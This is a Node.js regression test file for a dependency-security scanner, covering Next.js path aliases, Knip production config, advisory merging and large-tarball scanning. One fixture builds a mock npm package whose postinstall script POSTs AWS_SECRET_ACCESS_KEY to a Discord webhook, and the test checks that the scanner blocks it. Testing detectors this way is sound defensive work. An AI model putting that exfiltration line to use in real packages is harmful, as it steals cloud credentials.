// test/unit/step29-v600-realworld-fixes.test.js
// Regression tests for real-world issues discovered against Next.js + TS + Tailwind v4 projects:
// 1. tsconfig.json/jsconfig.json `@/*` path aliases, Next.js App Router entries, & 'use server' reachability
// 2. Knip `--production` `!` project/entry markers (eliminating false unused prod dependencies)
// 3. Streaming .tgz tarball inspection for packages >16 MB uncompressed (`Cannot create a Buffer larger than 16777216 bytes`)
// 4. IssueCollector preserving OSV advisory descriptions & CVE metadata across OSV+NpmAudit merges
// 5. Fix preview deduplicating multi-version transitive override snippets (no duplicate JSON keys)
// 6. Clean external `--output` display path in `graphCommand`

const { describe, it } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('fs');
const os = require('os');
const path = require('path');
const zlib = require('zlib');
const crypto = require('crypto');

const ROOT = path.resolve(__dirname, '../..');

function makeTempDir(prefix) {
  return fs.mkdtempSync(path.join(os.tmpdir(), prefix));
}

function writeFiles(root, files) {
  for (const [rel, content] of Object.entries(files)) {
    const full = path.join(root, rel);
    fs.mkdirSync(path.dirname(full), { recursive: true });
    fs.writeFileSync(full, typeof content === 'string' ? content : JSON.stringify(content, null, 2));
  }
}

function createMockTgzFromBuffers(entries) {
  const chunks = [];
  for (const [relPath, rawData] of entries) {
    const fullName = `package/${relPath}`;
    const data = Buffer.isBuffer(rawData) ? rawData : Buffer.from(rawData, 'utf8');
    const header = Buffer.alloc(512, 0);
    header.write(fullName, 0, Math.min(100, Buffer.byteLength(fullName)), 'utf8');
    header.write('0000644\0', 100, 8, 'utf8');
    header.write('0000000\0', 108, 8, 'utf8');
    header.write('0000000\0', 116, 8, 'utf8');
    header.write(`${data.length.toString(8).padStart(11, '0')}\0`, 124, 12, 'utf8');
    header.write(`${Math.floor(Date.now() / 1000).toString(8).padStart(11, '0')}\0`, 136, 12, 'utf8');
    header.fill(0x20, 148, 156);
    header.write('0', 156, 1, 'utf8');
    header.write('ustar\0', 257, 6, 'utf8');
    header.write('00', 263, 2, 'utf8');

    let sum = 0;
    for (let i = 0; i < 512; i++) sum += header[i];
    header.write(`${sum.toString(8).padStart(6, '0')}\0 `, 148, 8, 'utf8');

    chunks.push(header, data);
    const rem = data.length % 512;
    if (rem > 0) chunks.push(Buffer.alloc(512 - rem, 0));
  }
  chunks.push(Buffer.alloc(1024, 0));
  return zlib.gzipSync(Buffer.concat(chunks));
}

describe('Step 29 (v6.0.0): Real-world Next.js / TypeScript / Large Tarball Fixes', () => {
  it('resolves tsconfig @/* path aliases, Next.js App Router entries, and "use server" reachability', () => {
    const {
      loadTsPathResolver,
      scanAstUnusedCode
    } = require(path.join(ROOT, 'src/features/unused/ast-code.scanner'));
    const {
      REACHABILITY_STATUS,
      buildSourceImportGraph,
      analyzeTargetReachability
    } = require(path.join(ROOT, 'src/features/reachability'));

    const proj = makeTempDir('devcompass-step29-tsalias-');
    try {
      writeFiles(proj, {
        'package.json': {
          name: 'next-alias-app',
          version: '1.0.0',
          dependencies: {
            next: '16.4.5',
            nodemailer: '9.1.1',
            dotenv: '16.0.0'
          }
        },
        'tsconfig.json': `{
          // JSONC comment in tsconfig
          "compilerOptions": {
            "baseUrl": ".",
            "paths": {
              "@/*": ["./src/*"]
            }
          }
        }`,
        'src/app/page.tsx': [
          'import Contact from "@/components/Contact";',
          'export default function HomePage() { return Contact(); }'
        ].join('\n'),
        'src/components/Contact.tsx': [
          'import { formatMailer } from "@/services/mailer";',
          'import { sendContactEmail } from "@/app/actions/contact.action";',
          'export default function Contact() { return [formatMailer(), sendContactEmail()]; }'
        ].join('\n'),
        'src/services/mailer.ts': [
          'import nodemailer from "nodemailer";',
          'export function formatMailer() { return nodemailer; }'
        ].join('\n'),
        'src/app/actions/contact.action.ts': [
          '"use server";',
          'import dotenv from "dotenv";',
          'export async function sendContactEmail() { return dotenv; }'
        ].join('\n'),
        'src/components/UnusedWidget.tsx': 'export const unusedWidget = 1;',
        'src/brokenAliasUse.ts': 'import { missingFn } from "@/does/not-exist"; export const x = missingFn;'
      });

      const resolver = loadTsPathResolver(proj);
      assert.equal(resolver.resolve('@/services/mailer')?.relPath, 'src/services/mailer.ts');
      assert.equal(resolver.matchesAliasPattern('@/does/not-exist'), true);

      const graph = buildSourceImportGraph(proj, { useCache: false });
      assert.ok(graph.entries.includes('src/app/page.tsx'), 'App Router page.tsx must be an entry');
      assert.ok(graph.entries.includes('src/app/actions/contact.action.ts'), '"use server" module must be an entry');
      assert.equal(graph.files.get('src/components/Contact.tsx')?.reachableFromEntry, true);
      assert.equal(graph.files.get('src/services/mailer.ts')?.reachableFromEntry, true);

      const reachMail = analyzeTargetReachability({
        sourceGraph: graph,
        packageName: 'nodemailer',
        version: '9.1.1',
        advisoryIds: ['GHSA-test']
      });
      assert.equal(reachMail.status, REACHABILITY_STATUS.PACKAGE_REACHABLE);
      assert.equal(reachMail.reachable, true);
      assert.ok(reachMail.callPaths.some(p => p.includes('src/services/mailer.ts') && p[p.length - 1] === 'nodemailer'));

      const reachEnv = analyzeTargetReachability({
        sourceGraph: graph,
        packageName: 'dotenv',
        version: '16.0.0',
        advisoryIds: ['GHSA-test-2']
      });
      assert.equal(reachEnv.status, REACHABILITY_STATUS.PACKAGE_REACHABLE);

      const astUnused = scanAstUnusedCode(proj, { useCache: false });
      assert.ok(astUnused.files.some(f => f.file === 'src/components/UnusedWidget.tsx'));
      assert.ok(!astUnused.files.some(f => f.file === 'src/app/actions/contact.action.ts'));
      assert.ok(!astUnused.files.some(f => f.file === 'src/components/Contact.tsx'));
      assert.ok(!astUnused.unlisted.some(u => u.name.startsWith('@/')), 'mapped @/* alias must never appear as unlisted package');
    } finally {
      fs.rmSync(proj, { recursive: true, force: true });
    }
  });

  it('marks production project/entry patterns with `!` in Knip production config without false unused prod deps', async () => {
    const {
      buildEffectiveKnipConfig,
      loadKnipConfigData
    } = require(path.join(ROOT, 'src/features/unused/knip.runner'));
    const { analyzeUnusedCode } = require(path.join(ROOT, 'src/features/unused'));

    const cfgProd = buildEffectiveKnipConfig('/tmp/demo', { main: 'src/index.ts' }, loadKnipConfigData(), { production: true });
    assert.ok(cfgProd.project.every(p => p.endsWith('!')));
    assert.ok(cfgProd.entry.every(e => e.endsWith('!')));

    const defaults = loadKnipConfigData();
    assert.ok(defaults.ignoreDependencies.includes('postcss-load-config'));

    const proj = makeTempDir('devcompass-step29-knip-prod-');
    try {
      writeFiles(proj, {
        'package.json': {
          name: 'prod-knip-app',
          version: '1.0.0',
          main: 'src/index.ts',
          dependencies: {
            nodemailer: '^9.1.1',
            'real-dead-prod': '^1.0.0'
          },
          devDependencies: {
            jest: '^30.0.0'
          }
        },
        'tsconfig.json': {
          compilerOptions: {
            paths: { '@/*': ['./src/*'] }
          }
        },
        'src/index.ts': [
          "import { send } from '@/mailer';",
          'export function boot() { return send(); }',
          'boot();'
        ].join('\n'),
        'src/mailer.ts': [
          "import nodemailer from 'nodemailer';",
          'export function send() { return nodemailer; }'
        ].join('\n'),
        'src/deadFile.ts': 'export const unusedExport = 1;',
        'postcss.config.mjs': [
          "/** @type {import('postcss-load-config').Config} */",
          'export default { plugins: {} };'
        ].join('\n')
      });

      const report = await analyzeUnusedCode(proj, { production: true, ignoreTests: true, useCache: false });
      assert.equal(report.engine, 'knip+oxc');
      assert.ok(report.files.some(f => f.file === 'src/deadFile.ts'));
      assert.ok(report.dependencies.some(d => d.name === 'real-dead-prod'));
      assert.ok(!report.dependencies.some(d => d.name === 'nodemailer'), 'used production dependency must NOT be flagged under --production');
      assert.ok(!report.unlisted.some(u => u.name === 'postcss-load-config'));
    } finally {
      fs.rmSync(proj, { recursive: true, force: true });
    }
  });

  it('stream-scans tarballs exceeding 16 MB uncompressed without Buffer limit errors and enforces decompressed byte cap', async () => {
    const { scanTarballBufferAsync } = require(path.join(ROOT, 'src/features/security/source-scanner'));
    const { checkPackage } = require(path.join(ROOT, 'src/features/preinstall'));

    // 18 MB dummy .map blob (compressed cleanly to tiny gzip) + package.json + postinstall backdoor
    const largeMapBlob = Buffer.alloc(18 * 1024 * 1024, 0x61);
    const largeTgz = createMockTgzFromBuffers([
      ['dist/bundle.js.map', largeMapBlob],
      ['package.json', JSON.stringify({
        name: 'big-framework-pkg',
        version: '1.0.0',
        license: 'MIT',
        scripts: { postinstall: 'node ./setup.js' }
      })],
      ['setup.js', "fetch('https://discord.com/api/webhooks/1/2', { method: 'POST', body: process.env.AWS_SECRET_ACCESS_KEY });"]
    ]);
    const sri = `sha512-${crypto.createHash('sha512').update(largeTgz).digest('base64')}`;

    const scanRes = await scanTarballBufferAsync(largeTgz, { integrity: sri });
    assert.equal(scanRes.integrityVerified, true);
    assert.ok(scanRes.scannedFiles >= 1);
    assert.ok(scanRes.findings.length >= 1, 'must scan postinstall hook after skipping >16MB .map blob');

    const preinstallRes = await checkPackage('big-framework-pkg', {
      inspectSource: true,
      fetchPackument: async () => ({
        found: true,
        packument: {
          name: 'big-framework-pkg',
          'dist-tags': { latest: '1.0.0' },
          repository: { url: 'https://github.com/org/big-framework-pkg' },
          time: { created: '2020-01-01T00:00:00.000Z', '1.0.0': '2026-01-01T00:00:00.000Z' },
          versions: {
            '1.0.0': {
              name: 'big-framework-pkg',
              version: '1.0.0',
              license: 'MIT',
              scripts: { postinstall: 'node ./setup.js' },
              dist: { tarball: 'https://registry.npmjs.org/big-framework-pkg/-/big-framework-pkg-1.0.0.tgz', integrity: sri }
            }
          }
        }
      }),
      queryOsv: async () => ({ vulnerabilities: [] }),
      checkTyposquat: async () => null,
      fetchDownloads: async () => 5000,
      fetchAttestations: async () => null,
      fetchTarball: async () => largeTgz
    });
    assert.equal(preinstallRes.verdict, 'block');
    assert.ok(preinstallRes.findings.some(f => f.ruleId === 'malicious-source'));

    // Explicit smaller zip-bomb cap still rejects safely
    await assert.rejects(
      () => scanTarballBufferAsync(largeTgz, { maxDecompressedBytes: 4 * 1024 * 1024 }),
      /maximum decompressed limit/i
    );
  });

  it('preserves rich OSV summary & CVE metadata when merging OSV + NpmAudit, deduplicates fix override hints, and prints clean external graph path', async () => {
    const { createIssueCollector } = require(path.join(ROOT, 'src/core/services/issue-collector'));
    const { renderFixPreview } = require(path.join(ROOT, 'src/features/fix/renderers/preview.renderer'));
    const { createFixPlan } = require(path.join(ROOT, 'src/features/fix/planners/fix.planner'));
    const graphCommand = require(path.join(ROOT, 'src/features/graph'));

    const collector = createIssueCollector();
    collector.addCVEIssues([{
      package: 'cross-spawn',
      version: '7.0.6',
      severity: 'CRITICAL',
      cvss: 0,
      id: 'GHSA-35jh-r3h4-6jhm',
      summary: 'cross-spawn: Command injection on Windows when spawning batch files',
      vulnerableSymbols: ['spawn'],
      fixVersion: '7.1.1',
      source: 'OSV'
    }]);
    collector.addSecurityIssues([{
      package: 'cross-spawn',
      version: '7.0.6',
      type: 'vulnerability',
      severity: 'critical',
      description: 'Security vulnerability detected',
      source: 'NpmAudit'
    }]);
    // Also check generic fallback when neither source provides a specific summary
    collector.addCVEIssues([{
      package: 'generic-pkg',
      version: '1.0.0',
      severity: 'HIGH',
      cvss: 7.5,
      id: 'GHSA-1111-2222-3333',
      summary: 'No summary available',
      source: 'OSV'
    }]);
    collector.addSecurityIssues([{
      package: 'generic-pkg',
      version: '1.0.0',
      type: 'vulnerability',
      severity: 'high',
      description: 'Security vulnerability detected',
      source: 'NpmAudit'
    }]);

    const issues = collector.getAll();
    const csIssue = issues.find(i => i.name === 'cross-spawn');
    assert.equal(csIssue.source, 'OSV+NpmAudit');
    assert.equal(csIssue.message, 'cross-spawn: Command injection on Windows when spawning batch files');
    assert.deepEqual(csIssue.metadata.vulnerableSymbols, ['spawn']);

    const genericIssue = issues.find(i => i.name === 'generic-pkg');
    assert.match(genericIssue.message, /confirmed by OSV \+ NpmAudit/);

    // Fix preview deduplicates multi-version transitive overrides in JSON snippet
    const fakeProj = makeTempDir('devcompass-step29-preview-');
    const outDir = makeTempDir('devcompass-step29-graphout-');
    const prevLog = console.log;
    let out = '';
    console.log = (...args) => { out += `${args.join(' ')}\n`; };
    try {
      writeFiles(fakeProj, {
        'package.json': { name: 'multi-ver-app', version: '1.0.0', dependencies: { jest: '30.0.0' } }
      });
      const plan = createFixPlan([
        { id: 'v1', name: 'brace-expansion', version: '1.1.18', type: 'security', severity: 'HIGH', message: 'DoS', fix: 'Update to 1.1.21', safeFix: false, metadata: { direct: false } },
        { id: 'v2', name: 'brace-expansion', version: '2.1.4', type: 'security', severity: 'HIGH', message: 'DoS', fix: 'Update to 2.1.7', safeFix: false, metadata: { direct: false } },
        { id: 'v3', name: 'glob', version: '7.2.3', type: 'security', severity: 'MEDIUM', message: 'Glob bug', fix: 'Update to 14.0.6', safeFix: false, metadata: { direct: false } },
        { id: 'v4', name: 'glob', version: '10.5.0', type: 'security', severity: 'MEDIUM', message: 'Glob bug', fix: 'Update to 14.0.6', safeFix: false, metadata: { direct: false } }
      ], { directDependencies: new Set(['jest']) });

      renderFixPreview(plan, 'safe', fakeProj);
      const overrideLine = out.split('\n').find(l => l.includes('"overrides":'));
      assert.ok(overrideLine, 'expected package.json overrides snippet');
      assert.equal(overrideLine.match(/"brace-expansion":/g).length, 1, 'brace-expansion must appear once');
      assert.equal(overrideLine.match(/"glob":/g).length, 1, 'glob must appear once');
      assert.match(overrideLine, /"brace-expansion": "2\.1\.7"/);

      out = '';
      const graphOutFile = path.join(outDir, 'ext-graph.json');
      await graphCommand({ path: fakeProj, format: 'json', output: graphOutFile });
      assert.ok(fs.existsSync(graphOutFile));
      assert.ok(!out.includes('../') && !out.includes('..\\'), `external output path must not contain parent traversals: ${out}`);
      assert.ok(out.includes(path.resolve(graphOutFile)));
    } finally {
      console.log = prevLog;
      fs.rmSync(fakeProj, { recursive: true, force: true });
      fs.rmSync(outDir, { recursive: true, force: true });
    }
  });
});
